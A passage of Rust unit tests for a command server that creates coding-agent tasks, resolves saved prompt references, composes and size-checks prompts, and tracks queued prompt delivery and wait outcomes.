        assert_eq!(params["name"], "", "the webview names it after the PR's branch");
        assert_eq!(params["pr"], 42);
        assert_eq!(params["prompt"], "Run the deep-review skill.\n\nIf nothing is blocking, approve it.");
    }

    #[test]
    fn review_takes_a_named_prompt_and_a_name_over_the_defaults() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(review_lib()));
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut cmd = review_cmd(5);
        if let Command::New { prompt_ref, prompt, name, .. } = &mut cmd {
            *prompt_ref = Some("builtin:review".into());
            *prompt = Some("Focus on auth.".into());
            *name = "look-at-5".into();
        }
        assert!(handle(&req(cmd, Some("tok")), &host).ok);
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "new_task").unwrap();
        assert_eq!(params["name"], "look-at-5");
        assert_eq!(params["prompt"], "Review the diff.\n\nFocus on auth.");
    }

    #[test]
    fn review_with_nothing_tagged_is_refused_before_any_task_exists() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let err = handle(&req(review_cmd(77), Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("tagged for code review"), "{}", err.message);
        let calls = host.rpc_calls.lock().unwrap();
        assert!(calls.iter().all(|(m, _)| m != "new_task"));
    }

    #[test]
    fn review_refuses_shapes_that_name_another_branch_and_a_second_review() {
        let host = StubHost::default();
        for (field, value) in [("checkout", "main"), ("from", "/tmp/wt")] {
            let mut cmd = review_cmd(3);
            if let Command::New { checkout, from, .. } = &mut cmd {
                if field == "checkout" { *checkout = Some(value.into()) } else { *from = Some(value.into()) }
            }
            let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest, "{field}");
        }
        assert_eq!(handle(&req(review_cmd(0), Some("tok")), &host).error.unwrap().code, ErrorCode::BadRequest);
        // The same PR again: the existing review task is named, nothing is made.
        let mut host = StubHost::default();
        host.tasks.push(task("rv", "review-pr-8", "p1", "/tasks/web/review-pr-8"));
        let err = handle(&req(review_cmd(8), Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::Conflict);
        assert!(err.message.contains("review-pr-8"), "{}", err.message);
    }

    #[test]
    fn new_with_prompt_ref_composes_and_fails_fast() {
        // Bad selector: the error lands BEFORE any task exists.
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some("nope".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::NotFound);
        {
            let calls = host.rpc_calls.lock().unwrap();
            assert_eq!(
                calls.iter().map(|(m, _)| m.as_str()).collect::<Vec<_>>(),
                vec!["list_prompts"],
                "a bad -P must never reach new_task"
            );
        }

        // Good selector + literal text: the webview receives ONE composed
        // prompt (body, blank line, text); prompt_ref never crosses the RPC.
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut cmd = new_cmd("shiny", Some("web"));
        if let Command::New { prompt, prompt_ref, .. } = &mut cmd {
            *prompt = Some("extra context".into());
            *prompt_ref = Some("builtin:review".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "new_task").expect("new_task ran");
        assert_eq!(params["prompt"], "Review the diff.\n\nextra context");
        assert!(params.get("prompt_ref").is_none_or(|v| v.is_null()));
    }

    #[test]
    fn send_with_prompt_ref_alone_delivers_the_body() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { prompt, prompt_ref, .. } = &mut cmd {
            *prompt = String::new();
            *prompt_ref = Some("Commit".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").expect("send ran");
        // The body's trailing newline is normalized away; no literal
        // text, so no blank-line seam either.
        assert_eq!(params["prompt"], "Commit the work.");
    }

    #[test]
    fn prompt_ref_with_an_empty_body_is_refused() {
        // With AND without -p text: an empty body must refuse by name,
        // never deliver a junk-prefixed "\n\ntext" composition.
        for literal in ["", "do it anyway"] {
            let host = StubHost::default();
            host.script_rpc("list_prompts", Ok(prompt_lib()));
            let mut cmd = send_cmd("solo", false);
            if let Command::Send { prompt, prompt_ref, .. } = &mut cmd {
                *prompt = literal.into();
                *prompt_ref = Some("Empty".into());
            }
            let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::Unsupported);
            assert!(err.message.contains("empty body"), "{}", err.message);
        }
    }

    #[test]
    fn tab_prompt_ref_fails_before_the_tab_opens() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let mut cmd = tab_cmd("solo", proto::TabKind::Agent { id: "claude".into() });
        if let Command::Tab { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some("nope".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::NotFound);
        {
            let calls = host.rpc_calls.lock().unwrap();
            assert_eq!(
                calls.iter().map(|(m, _)| m.as_str()).collect::<Vec<_>>(),
                vec!["list_prompts"],
                "a bad -P must never open a tab"
            );
        }

        // -P alone counts as "a prompt rides this tab": refused on the
        // promptless kinds before any RPC, exactly like -p.
        let host = StubHost::default();
        let mut cmd = tab_cmd("solo", proto::TabKind::Shell);
        if let Command::Tab { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some("builtin:review".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
        // And -P satisfies `--wait needs a prompt`.
        let mut cmd = tab_cmd("solo", proto::TabKind::Agent { id: "claude".into() });
        if let Command::Tab { prompt_ref, wait, .. } = &mut cmd {
            *prompt_ref = Some("nope".into());
            *wait = true;
        }
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        // Reaches resolution (not the --wait guard), which then misses.
        assert_eq!(err.code, ErrorCode::NotFound);
    }

    #[test]
    fn compose_prompt_contract() {
        // Body, ONE blank line, text: the documented composition.
        assert_eq!(compose_prompt("body", Some("text")), "body\n\ntext");
        // ALL trailing body whitespace is normalized so the seam is
        // exactly one blank line regardless of how the prompt was
        // authored, including a trailing whitespace-only line (the
        // Settings-textarea shape).
        assert_eq!(compose_prompt("body\n\n", Some("text")), "body\n\ntext");
        assert_eq!(compose_prompt("body\n \n", Some("text")), "body\n\ntext");
        // ...and leading whitespace on the TEXT side: piped stdin often
        // opens with blank lines (the `-p -` handoff shape).
        assert_eq!(compose_prompt("body", Some("\n\ntext")), "body\n\ntext");
        assert_eq!(compose_prompt("body\n", Some(" \ntext")), "body\n\ntext");
        // No literal text (or blank): the body stands alone.
        assert_eq!(compose_prompt("body\n", None), "body");
        assert_eq!(compose_prompt("body", Some("   ")), "body");
    }

    #[test]
    fn empty_prompt_selectors_are_refused_on_the_wire() {
        // The shipped CLI pre-rejects `-P ""`, but the wire is a public
        // surface (handle_send's rule): without the server guard, ""
        // would title-match the unnamed placeholder prompts the GUI's
        // "New prompt" button persists.
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let err = handle(&req(Command::Prompts { selector: Some("  ".into()) }, Some("tok")), &host)
            .error
            .expect("refused");
        assert_eq!(err.code, ErrorCode::BadRequest);
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some(String::new());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::BadRequest);
    }

    #[test]
    fn send_prompt_ref_failures_never_reach_delivery() {
        // The send-side fail-fast twin of the new/tab assertions: a bad
        // selector must resolve (and fail) before send_prompt runs or a
        // delivery id is registered.
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some("nope".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::NotFound);
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(
            calls.iter().map(|(m, _)| m.as_str()).collect::<Vec<_>>(),
            vec!["list_prompts"],
            "a bad -P must never reach send_prompt"
        );
    }

    #[test]
    fn prompts_show_budgets_an_oversized_body() {
        // Reply lines cap at MAX_LINE_BYTES post-escape; a pasted-spec
        // body must arrive trimmed with a marker, never break the
        // connection (the logs/diff rule).
        let big = "x".repeat(1024 * 1024);
        let host = StubHost::default();
        host.script_rpc(
            "list_prompts",
            Ok(serde_json::json!({ "prompts": [
                { "id": "cst-big", "title": "Big", "body": big,
                  "builtin": false, "enabled": true, "modified": false },
            ]})),
        );
        let reply =
            handle(&req(Command::Prompts { selector: Some("cst-big".into()) }, Some("tok")), &host);
        // The whole REPLY line fits the wire cap.
        assert!(serde_json::to_string(&reply).unwrap().len() as u64 <= proto::MAX_LINE_BYTES);
        let Some(ReplyData::Prompts(p)) = reply.data else { panic!("expected prompts") };
        let body = p.prompts[0].body.as_deref().expect("body present");
        assert!(body.len() < 900 * 1024, "body was not trimmed: {} bytes", body.len());
        // The FLAG carries the truncation; the body itself gets no
        // marker text (a marker would pipe into an agent as
        // instructions via `show | send -p -`).
        assert!(p.prompts[0].truncated);
        assert!(body.chars().all(|c| c == 'x'), "marker text leaked into the body");
    }

    #[test]
    fn prompts_show_refuses_an_empty_body_and_clips_runaway_titles() {
        // `show` refuses like `-P` does: printing nothing with exit 0
        // would make the documented `show | send -p -` pipe fail later
        // with a misleading stdin error. And a pasted-document TITLE
        // must not blow the reply line (Settings has no length cap).
        let big_title = "t".repeat(64 * 1024);
        let host = StubHost::default();
        host.script_rpc(
            "list_prompts",
            Ok(serde_json::json!({ "prompts": [
                { "id": "cst-4", "title": "Empty", "body": " ",
                  "builtin": false, "enabled": true, "modified": false },
                { "id": "cst-long", "title": big_title, "body": "b",
                  "builtin": false, "enabled": true, "modified": false },
            ]})),
        );
        let err = handle(&req(Command::Prompts { selector: Some("Empty".into()) }, Some("tok")), &host)
            .error
            .expect("refused");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("empty body"), "{}", err.message);
        let reply = handle(&req(Command::Prompts { selector: None }, Some("tok")), &host);
        assert!(serde_json::to_string(&reply).unwrap().len() as u64 <= proto::MAX_LINE_BYTES);
        let Some(ReplyData::Prompts(p)) = reply.data else { panic!("expected prompts") };
        let long = p.prompts.iter().find(|e| e.id == "cst-long").expect("listed");
        assert!(long.title.len() < 3 * 1024, "title not clipped: {} bytes", long.title.len());
        assert!(long.title.ends_with("..."));
    }

    #[test]
    fn prompt_ref_cannot_bypass_the_prompt_size_gate() {
        // The CLI's 900 KB gate ran on the literal alone; the body
        // substitutes server-side, so the COMPOSED prompt re-checks.
        let big = "y".repeat(950 * 1024);
        let host = StubHost::default();
        host.script_rpc(
            "list_prompts",
            Ok(serde_json::json!({ "prompts": [
                { "id": "cst-huge", "title": "Huge", "body": big,
                  "builtin": false, "enabled": true, "modified": false },
            ]})),
        );
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { prompt_ref, .. } = &mut cmd {
            *prompt_ref = Some("cst-huge".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("too large"), "{}", err.message);
        // Refused before any delivery machinery ran.
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls.iter().map(|(m, _)| m.as_str()).collect::<Vec<_>>(), vec!["list_prompts"]);
    }

    // ── send ─────────────────────────────────────────────────────────

    fn send_cmd(task: &str, wait: bool) -> Command {
        Command::Send {
            task: Some(task.into()),
            project: None,
            prompt: "run the tests".into(),
            prompt_ref: None,
            resume: false,
            fresh: false,
            wait,
            timeout_ms: None,
            tab: None,
            now: false,
            cwd: None,
            caller_task: None,
        }
    }

    #[test]
    fn send_delivers_to_a_running_agent() {
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let reply = handle(&req(send_cmd("solo", false), Some("tok")), &host);
        let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
        assert_eq!(s.task_id, "w3");
        assert_eq!(s.mode, proto::send_mode::DELIVERED);
        assert!(s.capable);
        assert!(s.wait.is_none());
        // The RPC carried the prompt and a minted prompt id.
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
        assert_eq!(params["taskId"], "w3");
        assert_eq!(params["prompt"], "run the tests");
        assert!(params["promptId"].as_str().is_some_and(|p| !p.is_empty()));
        // Off unless asked for: an ordinary send must keep queueing.
        assert_eq!(params["now"], false);
    }

    #[test]
    fn send_prefers_spawned_by_tab_for_child_replies_and_ignores_closed_tab() {
        let mut host = StubHost::default();
        let mut child = task("child1", "child-fix", "p1", "/tasks/web/child-fix");
        child.spawned_by = Some("w3".into());
        child.spawned_by_tab = Some("pane-agent".into());
        host.tasks.push(child);
        push_tabs_and_panes(
            &host,
            "w3",
            "working",
            vec![tab_state("tab-a", "agent", "claude", "claude", Some("working"), true, true)],
            vec![tab_state("pane-agent", "agent", "codex", "codex", Some("idle"), true, false)],
        );
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true, "tabId": "pane-agent" })),
        );

        let mut cmd = send_cmd("solo", true);
        if let Command::Send { caller_task, .. } = &mut cmd {
            *caller_task = Some("child1".into());
        }
        let reply = std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&req(cmd, Some("tok")), &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            push_tabs_and_panes(
                &host,
                "w3",
                "working",
                vec![tab_state("tab-a", "agent", "claude", "claude", Some("working"), true, true)],
                vec![tab_state("pane-agent", "agent", "codex", "codex", Some("done"), true, false)],
            );
            t.join().unwrap()
        });
        let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
        assert_eq!(s.wait.as_ref().map(|w| w.outcome), Some(WaitOutcome::Done));
        {
            let calls = host.rpc_calls.lock().unwrap();
            let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
            assert_eq!(params["preferredTabId"], "pane-agent");
        }

        // Even when Rust's cache has no snapshot yet OR a stale stored id equals a
        // sibling tab's title, Rust forwards the raw stored id untouched so the
        // frontend store checks exact live tab ids without title misrouting.
        host.rpc_calls.lock().unwrap().clear();
        host.cache.update(HashMap::new());
        host.tasks.iter_mut().find(|t| t.id == "child1").unwrap().spawned_by_tab =
            Some("claude".into());
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { caller_task, .. } = &mut cmd {
            *caller_task = Some("child1".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        {
            let calls = host.rpc_calls.lock().unwrap();
            let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
            assert_eq!(params["preferredTabId"], "claude");
        }

        // A sibling's title must not be re-resolved by Rust even when live in cache.
        push_tabs_and_panes(
            &host,
            "w3",
            "idle",
            vec![
                tab_state("tab-a", "agent", "codex", "codex", Some("idle"), true, true),
                tab_state("tab-b", "agent", "claude", "stale-id", Some("idle"), true, false),
            ],
            vec![],
        );
        host.rpc_calls.lock().unwrap().clear();
        host.tasks.iter_mut().find(|t| t.id == "child1").unwrap().spawned_by_tab =
            Some("stale-id".into());
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { caller_task, .. } = &mut cmd {
            *caller_task = Some("child1".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        {
            let calls = host.rpc_calls.lock().unwrap();
            let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
            assert_eq!(params["preferredTabId"], "stale-id");
        }

        // Unrelated caller tasks (not spawned by target) do not forward preferredTabId.
        host.rpc_calls.lock().unwrap().clear();
        host.tasks.iter_mut().find(|t| t.id == "child1").unwrap().spawned_by = Some("w1".into());
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { caller_task, .. } = &mut cmd {
            *caller_task = Some("child1".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
        assert!(params["preferredTabId"].is_null());
    }

    #[test]
    fn send_now_reaches_the_webview_and_excludes_resume_and_fresh() {
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { now, .. } = &mut cmd {
            *now = true;
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        {
            let calls = host.rpc_calls.lock().unwrap();
            let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
            // The webview owns the queue, so the flag is only worth anything
            // if it gets there.
            assert_eq!(params["now"], true);
        }
        // It is about a RUNNING agent; resume and fresh are about one that
        // is not. A hand-rolled client gets told, not one of the two.
        for respawn in ["resume", "fresh"] {
            let mut cmd = send_cmd("solo", false);
            if let Command::Send { now, resume, fresh, .. } = &mut cmd {
                *now = true;
                if respawn == "resume" { *resume = true } else { *fresh = true }
            }
            let reply = handle(&req(cmd, Some("tok")), &host);
            assert!(!reply.ok, "now + {respawn} was accepted");
            assert!(reply.error.unwrap().message.contains("--now"));
        }
    }

    #[test]
    fn send_queued_emits_the_queued_event() {
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "queued", "capable": true })),
        );
        let mut sink = VecSink::default();
        let reply = handle_request(&req(send_cmd("solo", false), Some("tok")), &host, &mut sink);
        let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
        assert_eq!(s.mode, proto::send_mode::QUEUED);
        assert!(sink.events.iter().any(|e| e.event == "queued"), "{:?}", sink.events);
    }

    #[test]
    fn send_maps_webview_domain_errors() {
        // The sentinel-prefixed domain failures keep their class; a raw
        // failure is internal.
        for (raw, code, needle) in [
            (
                "cli_send:no_agent: no agent is running in this task. Rerun with --resume or --fresh.",
                ErrorCode::Unsupported,
                "--resume",
            ),
            (
                "cli_send:no_session: this task has no prior agent session; use --fresh.",
                ErrorCode::Unsupported,
                "--fresh",
            ),
            (
                "cli_send:not_capable: work-done detection is disabled for this agent.",
                ErrorCode::Unsupported,
                "work-done",
            ),
            ("webview exploded", ErrorCode::Internal, "webview exploded"),
        ] {
            let host = StubHost::default();
            host.script_rpc("send_prompt", Err(raw.into()));
            let reply = handle(&req(send_cmd("solo", true), Some("tok")), &host);
            let err = reply.error.expect("error");
            assert_eq!(err.code, code, "{raw}");
            assert!(err.message.contains(needle), "{}", err.message);
        }
    }

    #[test]
    fn send_rejects_empty_prompts_and_conflicting_flags() {
        let host = StubHost::default();
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { prompt, .. } = &mut cmd {
            *prompt = "   ".into();
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { resume, fresh, .. } = &mut cmd {
            *resume = true;
            *fresh = true;
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        // Nothing reached the webview.
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn send_wait_tracks_delivery_then_settles() {
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let request = req(send_cmd("solo", true), Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            std::thread::sleep(Duration::from_millis(50));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
            let wait = s.wait.expect("wait result");
            assert_eq!(wait.outcome, WaitOutcome::Done);
        });
    }

    #[test]
    fn send_wait_queued_outlives_the_delivery_timeout() {
        // A prompt queued behind a long turn must NOT hit the fixed
        // delivery timeout: the queue itself is the liveness signal.
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "queued", "capable": true })),
        );
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 1, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let request = req(send_cmd("solo", true), Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            // Sit past DELIVERY_TIMEOUT (300ms under cfg(test)) with the
            // prompt still queued, then drain: deliver + settle.
            std::thread::sleep(DELIVERY_TIMEOUT + Duration::from_millis(100));
            host.reports.resolve(&prompt_id, Ok(()));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            std::thread::sleep(Duration::from_millis(50));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
            assert_eq!(s.wait.expect("wait result").outcome, WaitOutcome::Done);
        });
    }

    #[test]
    fn send_wait_ignores_a_stale_sibling_done() {
        // The cache is a TASK-level aggregate: a sibling tab's old
        // "done" badge must not read as OUR turn settling the moment
        // delivery confirms. The wait holds until a real working edge
        // (or the idle grace); trusting the stale done was a false
        // instant exit 0.
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        // Stale state from an earlier turn, pushed before the send.
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 2, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let request = req(send_cmd("solo", true), Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            // Well inside the idle grace (200ms under cfg(test)): the
            // stale done must NOT have settled the wait.
            std::thread::sleep(Duration::from_millis(100));
            assert!(!t.is_finished(), "stale sibling done settled the wait");
            // The real turn: working, then done.
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 2, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            std::thread::sleep(Duration::from_millis(30));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 2, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
            assert_eq!(s.wait.expect("wait result").outcome, WaitOutcome::Done);
        });
    }

    #[test]
    fn send_wait_queued_reports_needs_input_when_the_turn_stops_for_it() {
        // The drain only advances on work-done; a turn that ends
        // ASKING for input strands the queue until a human answers.
        // That is exit 3 (the prompt stays queued), never a silent
        // hang to the timeout.
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "queued", "capable": true })),
        );
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "waiting".into(), tabs: 1, queued: 1, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let reply = handle(&req(send_cmd("solo", true), Some("tok")), &host);
        let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
        let wait = s.wait.expect("wait result");
        assert_eq!(wait.outcome, WaitOutcome::NeedsInput);
        assert!(wait.detail.as_deref().unwrap_or("").contains("queued"), "{wait:?}");
    }

    #[test]
    fn wait_errors_when_the_agent_vanishes_mid_wait() {
        // A tab closed (or task stopped) mid-wait flips the state to
        // "inactive". That is not "settled done": exit 0 would send a
        // script off to read a deliverable that was never written.
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let request = req(wait_cmd("solo", None), Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            std::thread::sleep(Duration::from_millis(50));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "inactive".into(), tabs: 0, queued: 0, capable: false, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let err = reply.error.expect("error, not a false done");
            assert_eq!(err.code, ErrorCode::Unsupported);
            assert!(err.message.contains("went away"), "{}", err.message);
        });
    }

    #[test]
    fn send_wait_queued_drain_with_a_late_report_is_not_a_false_exit_9() {
        // The gone-detector's window: the queue drains (delivered!) and
        // the agent sits briefly non-working before the delivery report
        // propagates. A report landing INSIDE the grace must win; the
        // detector exists for lost reports, not slow ones.
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "queued", "capable": true })),
        );
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "waiting".into(), tabs: 1, queued: 1, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let request = req(send_cmd("solo", true), Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            // The human answers; the turn drains our prompt: the queue
            // empties on a non-working agent (the gone-detector arms)...
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "idle".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            // ...and the report lands a beat later, inside the grace.
            std::thread::sleep(Duration::from_millis(60));
            host.reports.resolve(&prompt_id, Ok(()));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            std::thread::sleep(Duration::from_millis(30));
            host.push_states(&[(
                "w3",
                TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]);
            let reply = t.join().unwrap();
            let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
            let wait = s.wait.expect("wait result");
            assert_eq!(wait.outcome, WaitOutcome::Done, "{wait:?}");
        });
    }

    #[test]
    fn every_webview_send_error_code_round_trips_to_a_domain_class() {
        // The cli_send: sentinel is produced in TypeScript (cliRpc.ts
        // sendErr) and consumed here (parse_send_error); the code set is
        // hand-maintained on both sides. Extract every code the webview
